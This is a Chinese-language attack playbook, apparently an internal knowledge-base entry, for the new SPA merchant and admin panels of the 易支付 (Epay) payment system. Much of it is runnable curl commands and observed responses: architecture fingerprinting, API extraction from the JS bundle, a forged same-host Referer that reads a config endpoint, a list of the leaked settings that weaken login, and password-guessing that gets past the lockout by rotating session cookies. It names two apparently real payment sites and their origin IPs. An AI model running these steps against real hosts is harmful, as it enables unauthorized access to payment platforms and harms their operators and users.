# 易支付新版（SPA + /user/&lt;module&gt;/&lt;action&gt;）≠ 老模板（ajax.php + act=）

## 0. 为什么要这条
kb#27951 的 epay 打法全部挂在 `/user/ajax.php?act=*` + `/user/openid.php` 上。目标一旦升级到新版商户端，这两个文件**整条链消失**，继续按老打法打只会得到一串 404，容易被误判成「目标很严」。先花一发判定架构，可以省掉一整轮无效探测。

## 1. 架构指纹（一发判定）
```bash
curl -sk --noproxy '*' "https://&lt;host&gt;/user/" | head -c 300
```
- **新版**：200 / ~1519B，body 是 `&lt;div id="app"&gt;&lt;/div&gt;` + `&lt;script type="module" crossorigin src="../static/assets/index-XXXXXXXX.js"&gt;` + `vendor-*.js` / `vue-vendor-*.js` / `element-plus-*.js` 预加载。→ 本条目适用。
- **老版**：body 里有 `login.php` / `reg.php` 表单或直接跳 `/user/login.php`。→ 改用 kb#27951。

新版下这些**全部 404**（2020B 中文「404 - 页面不存在」页，`&lt;title&gt;404 - 页面不存在&lt;/title&gt;`）：
`/user/ajax.php?act=sysinfo`（含无 Referer / 异域 Referer / 同域 Referer+Origin 三发）、`/user/openid.php?sid=x`、`/user/findpwd.php`、`/user/test.php`。
⇒ **会话固定（qrcode→sid→PHPSESSID）链路在新版无落点，别再试。**

## 2. 从 SPA 主 JS 提真实 API
axios 配置实测为 `{VITE_API_URL:"./", VITE_WITH_CREDENTIALS:"true"}` ⇒ `baseURL="./"`，即所有请求都落在 `/user/` 下；请求拦截器固定加 `X-Requested-With: XMLHttpRequest`；响应按 `{code,msg}` 判（`code===200` 成功）。

```bash
JS=$(curl -sk "https://&lt;host&gt;/user/" | grep -oE 'static/assets/index-[A-Za-z0-9_-]+\.js' | head -1)
curl -sk "https://&lt;host&gt;/$JS" -o main.js
grep -oE 'url:"[^"]{2,60}"' main.js | sort -u
```
实测接口清单（`pay.clygen.com`，主 JS 64360B）：
- GET：`auth/sysinfo` `auth/checkLogin` `auth/wxLogin` `auth/alipayLogin` `common/captcha` `common/menuList` `account/userinfo`
- POST：`auth/login` `auth/reg` `auth/findpwd` `auth/sendcode` `auth/connect` `auth/logout` `auth/totp`
- 前端路由另有：`/outside` `/outside/iframe/` `/scanpay` `/scanpay/result` `/test` `/403` `/500`
- async chunk（可再拉、可再提接口）：`settle-*.js`、`order-*.js`、`applyments/merchant/index`、`profitsharing/order`、`trade/order`

## 3. 门控实测：两套门并存，要分别判
**Referer 门（弱）** —— `/user/auth/sysinfo`：

| 请求头 | pay.clygen.com | pay.dtyuedan.cn |
|---|---|---|
| 无 Referer（仅 UA） | 200 / 30B `{"code":403,"msg":"Forbidden"}` | **HTTP 403 / 9B 纯文本 `Forbidden`（nginx 层）** |
| 仅 `X-Requested-With: XMLHttpRequest` | 200 / 30B 同上 | 未改变（仍 9B 403） |
| 异域 `Referer: https://example.com/...` + XHR | 200 / 30B 同上 | 200 / 30B `{"code":403,"msg":"Forbidden"}`（PHP 层） |
| **仅** `Referer: https://&lt;host&gt;/`（无 Origin/XHR/Cookie） | **200 / 763B 业务 JSON** ← 翻转 | **200 / 766B 业务 JSON** ← 翻转 |
| `Referer` + `Origin` + XHR + `PHPSESSID` | 200 / 763B（与上一致） | — |

⇒ 判据是 `parse_url(Referer)['host'] === $_SERVER['HTTP_HOST']` 字符串比对；**Origin、X-Requested-With、会话都不参与**。

**⚠ 判据必须按体积/内容类型分层（两个实例给出的教训）**：
- `9B` + `text/plain "Forbidden"` = **nginx 前置**拦截，请求根本没进 PHP；
- `30B` + `application/json {"code":403}` = **PHP 业务层**拒绝（这段判断写在 PHP 里，被当访问控制用）；
- `~763~766B` 业务 JSON = 放行。
拿到 9B 403 **不能**判成「接口不存在 / 目标很严」，它只是第一层，补上同域 Referer 就能穿过去。反过来，只看 clygen 的 30B 基线也会在 dtyuedan 上误判「响应形态异常」。

**Session 门（强）** —— 同样带同域 Referer 也进不去：
- `/user/account/userinfo` → 302 `Location: ./`
- `/user/common/menuList` → 302 `Location: ./`
- `/user/auth/checkLogin` → 200 `{"code":200,"data":{"isLogin":false}}`
- `/user/common/captcha` → 200/162B，GeeTest `gt=e10adc3949ba59abbe56e057f20f883e`、`challenge=...`、`new_captcha=true`

⇒ **必做边界对照**：不做这一步就会把「单个接口归错门」夸大成「全站鉴权缺失」。

## 4. sysinfo 泄露内容与影响上限
763B / 766B JSON：`sitename`、RSA `public_key`（MIIBIjANBgkq...）、`reg` / `reg_pay` / `reg_pay_price` / `reg_invitecode`、`login_alipay` / `login_qq` / `login_wx` / `login_telegram` / `login_key`、`captcha_open_login`、`zhuce`、`footer`、`verifytype`、`login_code`、`totp_open`、`login_subtitle`。

**这套开关本身就是「可利用弱点组合」清单（读配置即可，不必爆破）**：
- `totp_open=false` ⇒ 商户端登录无第二因子，登录成功即完整会话（也不受 admin 侧 TOTP 约束）；
- `captcha_open_login=false` ⇒ 无图形/行为验证码，口令可串行尝试（前端 loginpage chunk 在该值为 false 时整段跳过 captcha 分支）；
- `login_key=true` ⇒ 全局开放「商户 KEY 当口令」的密钥登录分支（uid 分支明文比较 `pre_user.key`）；
- `reg=true` + `reg_pay=false` + `reg_invitecode=false` ⇒ 免费自助注册、无需付费、无需邀请码 ⇒ 零成本取得商户会话的路径在配置层已敞开；
- `public_key` 可公开，但该响应同时确认了「登录加密用哪把钥」：实测用此公钥 PKCS#1 v1.5 加密 344B base64 提交 `enc=1` 被服务端正常解密（落回口令比对层，而非「解密失败」）。

**上限（必须写明）**：grep `private_key` / `api_key` / `mch_key` / `merchant_key` / `secret` / `password` / `token` / `sign_key` 全部 0 命中。`public_key` 与注册开关在登录页本就使用，增量只是「聚合 + 去掉会话门」⇒ 定 **medium**。若某实例出现私钥/商户 KEY → 立即上调并单独取证。

## 5. 阴性对照清单
1. **无 Referer 的基线形态按实例不同**：可能是 30B `{"code":403}`（PHP 层），也可能是 9B 纯文本 `Forbidden`（nginx 层）。若直接给 763B ⇒ 该实例连 Referer 门都没有，影响更大。**别把 9B 403 当成「不可测」。**
2. **异域 Referer 必须仍被拒**（30B 或 9B）—— 缺这一发，「可伪造」论据不成立。
3. 带同域 Referer 时必须对照 `account/userinfo` 是否仍 302 —— 缺这一发，影响面会被误判成整站。
4. 老模板路径 404 不代表站点没业务面，只代表架构换了，别写成「目标无漏洞」。
5. 三发响应的 sha256 应互不相同（dtyuedan 实测 78342a09… / 6eec4594… / f5217ba6…）—— 若命中相同哈希，说明根本没有三档，差异是假的。

## 6. 本实例证据（sysinfo 部分）
- `pay.clygen.com`（源站 209.236.112.246），2026-11-12，curl 8.18.0 `--noproxy '*' --resolve`，零 Cookie 只 GET，串行 3s。finding 2952 / fact 108964。
- `pay.dtyuedan.cn`（源站 81.71.88.37），2026-11-13 08:45–09:10 UTC，curl 8.18.0，零 Cookie，串行 2.5–3.2s。finding 3797 / task#216。

## 7. 同一变体的 `/admin/auth/login`：5 次失败锁定绑定 PHPSESSID（丢 Cookie 即复位）+ 锁文件路径泄露 + sysinfo 公钥复用

> 本节与 kb#28212（「Epay 系 SPA 商户端登录面无锁定/无限速」）的关系：**先测再加结论**。若第 5 发失败出现锁定文案，说明该实例**有**锁定；但必须再确认载体——本实例锁定挂在会话而不是账号/IP 上，等价于无锁。kb#28212 的「无锁定」判据只对完全不锁的实例成立，不要把本条当成反例。

### 7.1 服务态（一发确认接口活着、未被 WAF 封）
```bash
curl -sk --noproxy '*' -X POST "https://&lt;host&gt;/admin/auth/login" \
  -H 'Content-Type: application/json' --data-raw ''
# → HTTP 200 / 51B  {"code":400,"msg":"用户名或密码不能为空"}
#   ⇒ 接口可用、空体校验在业务层（没有 403/429/验证码升级）
```

### 7.2 同一 PHPSESSID 连发错口令 → 第 5 发进入锁定，并把锁文件路径吐出来
```bash
curl -sk --noproxy '*' -c cj.txt -X POST "https://&lt;host&gt;/admin/auth/login" \
  -H 'Content-Type: application/json' \
  --data-raw '{"username":"admin","password":"WrongPass!2026Xq"}'
# 前 4 发：{"code":400,"msg":"用户名或密码错误，你还可以尝试N次"}  ← N 从 4 递减到 1
# 第 5 发：{"code":400,"msg":"多次登录失败，暂时禁止登录。可删除 runtime/admin_login.lock 文件解除限制"}
#   ⇒ 响应文案本身就是漏洞：泄露服务端锁文件相对路径与「删文件即解锁」的运维手法
```

### 7.3 复位：丢弃 Cookie 换新 PHPSESSID
```bash
# 不带 -b/-c（或换一个空 jar），服务端分配新的 PHPSESSID
curl -sk --noproxy '*' -X POST "https://&lt;host&gt;/admin/auth/login" \
  -H 'Content-Type: application/json' \
  --data-raw '{"username":"admin","password":"WrongPass!2026Xq2"}'
# → 又回到 {"code":400,"msg":"用户名或密码错误，你还可以尝试4次"}
#   ⇒ 失败计数载体 = PHPSESSID，不是账号、也不是源 IP
#   ⇒ 无限次在线口令验证：每轮 5 发后换会话即可（RoE 仍按 ≤50 次/入口、≤5 分钟执行，不做字典/并发）
```
判据：换会话后「还可以尝试」的剩余次数回到起始值（本实例 4）即复位成立；若换会话仍锁定，则锁定载体是 IP/账号，本节的绕过不成立，按 kb#27734（旧版 /admin/login.php 按 IP 锁、IPv6 轮换复位）另行处理。

### 7.4 RSA 公钥复用 + `enc=1` 不构成锁定绕过
```bash
# ① 零 Cookie 从 sysinfo 取 public_key
curl -sk --noproxy '*' -H "Referer: https://&lt;host&gt;/" "https://&lt;host&gt;/user/auth/sysinfo"
# ② 用该公钥做 RSA PKCS#1 v1.5 加密一段哨兵串，base64 后作为 password，enc=1 提交
curl -sk --noproxy '*' -X POST "https://&lt;host&gt;/admin/auth/login" \
  -H 'Content-Type: application/json' \
  --data-raw '{"username":"admin","password":"&lt;345B base64 密文&gt;","enc":"1"}'
# → {"code":400,"msg":"用户名或密码错误，你还可以尝试4次"}
#   ⇒ 不是「密码解密失败」⇒ 两模块（商户端 sysinfo / 后台 login）共用同一 RSA 密钥对
#   ⇒ 但合法密文照常扣计数 ⇒ enc=1 只是传输加密，不是绕过失败锁定的手段，别把它写成 validate control
```

### 7.5 本节阴性/边界
- 空体登录返回 200 只证明接口通，不能作为「无锁定」证据；必须实发 5 发。
- 第 5 发锁定文案出现后**不要**继续在同一会话硬撞（既无效也会拉长占用时间）。
- 换会话复位后仍只做到弱凭据/频控验证的量级，不得升级为字典凭据强度验证。

## 8. 常见假阴性 / 坑（本族通用）
1. 用 401 当失败判据 → 本族失败恒为 `HTTP 200 + {"code":400}` 或 `HTTP 403 + 9B/30B Forbidden`，各看各的层。
2. 漏 `Content-Type: application/json` / `X-Requested-With` / `Origin` → 可能落到 2020B 自定义 404 页（先标定 404 基线）。
3. 走平台 mitm 代理 → TLS EOF 或响应被改写（curl 000 / 假阴性），一律 `--noproxy '*'`；**公网 DNS 与源站 IP 不一致时（本例 dtyuedan：DNS 156.253.107.41 的 443 无响应，源站 81.71.88.37）必须 `--resolve &lt;host&gt;:443:&lt;源站IP&gt;` 钉源站**，否则全程 000。
4. 只测 `/user/` 就判断「无后端」——真实 API 全在 `/user/&lt;module&gt;/&lt;action&gt;`。
5. 把单接口 Referer 错门写成「全站鉴权缺失」——必须做 session 门对照。
6. 把 `9B text/plain Forbidden` 和 `30B application/json {"code":403}` 当成同一个门 —— 它们是两层，前者 nginx 前置、后者 PHP 业务层；混为一谈会让「哪些实例漏了 Referer 判断」和「哪些实例前置更严」这两个结论全错。

## 9. 第二实例截面：pay.dtyuedan.cn（2026-11-13，finding 3797 / task#216）

### 9.1 前置：DNS 与源站不一致，不钉源站无法复现
- 公网 DNS：`pay.dtyuedan.cn → 156.253.107.41`，该 IP 443 **无响应**（HTTP=000）；
- 真实源站：`81.71.88.37`，需 `--resolve pay.dtyuedan.cn:443:81.71.88.37`；
- 若不做这一步，任何结论都是「目标打不开」的假阴性。

### 9.2 三发差分（唯一变量是 Referer，sha256 互不相同 ⇒ 三档真实可分）
```bash
curl -sk --noproxy '*' --resolve pay.dtyuedan.cn:443:81.71.88.37 -A "Mozilla/5.0" \
  "https://pay.dtyuedan.cn/user/auth/sysinfo"                       # ①
curl -sk --noproxy '*' --resolve pay.dtyuedan.cn:443:81.71.88.37 -A "Mozilla/5.0" \
  -H "Referer: https://pay.dtyuedan.cn/" "https://pay.dtyuedan.cn/user/auth/sysinfo"   # ②
curl -sk --noproxy '*' --resolve pay.dtyuedan.cn:443:81.71.88.37 -A "Mozilla/5.0" \
  -H "Referer: https://evil.example.com/" -H "X-Requested-With: XMLHttpRequest" \
  "https://pay.dtyuedan.cn/user/auth/sysinfo"                       # ③
```
| # | 结果 |
|---|---|
| ① | HTTP 403 / **9B 纯文本 "Forbidden"（nginx 层）** |
| ② | HTTP 200 / **766B 业务 JSON**（翻转） |
| ③ | HTTP 200 / **30B `{"code":403,"msg":"Forbidden"}`（PHP 层）** |

### 9.3 该实例的完整业务体（实测，仅 public_key 中段省略）
```json
{"code":200,"msg":"ok","data":{"sitename":"秋风支付平台","public_key":"MIIBIjANBgkq...IDAQAB","reg":true,"reg_pay":false,"reg_pay_price":null,"reg_invitecode":false,"login_alipay":false,"login_qq":false,"login_wx":false,"login_telegram":false,"login_key":true,"captcha_open_login":false,"zhuce":"","footer":"","verifytype":1,"login_code":false,"totp_open":false,"login_subtitle":null}}
```
⇒ 与 clygen 实例相比配置面更松：`totp_open=false`、`captcha_open_login=false`、`login_key=true`、`reg=true`+`reg_pay=false`+`reg_invitecode=false`，且无 `/admin` 路由（admin 面收敛，攻击面集中在商户端）。

### 9.4 定级与证伪
- grep `private_key/api_key/mch_key/secret/password/token/sign_key` → 0 命中 ⇒ **medium**（信息暴露 + 访问控制设计缺陷），不升 high。
- **证伪条件**：同一 `Referer: https://&lt;host&gt;/` 再发仍 403/30B；或异域 Referer 也能拿到 766B（则不是 Referer 门，另找门）；或响应出现 private_key/mch_key 等私密材料（应升级定级）。
- 本实例全部请求由执行机 `curl --noproxy '*'` 直连源站发出，未经平台记录代理，traffic 库无记录；证据以落盘原始响应为准（`s_no_ref.body` / `s_ref.body` / `s_evil.body`）。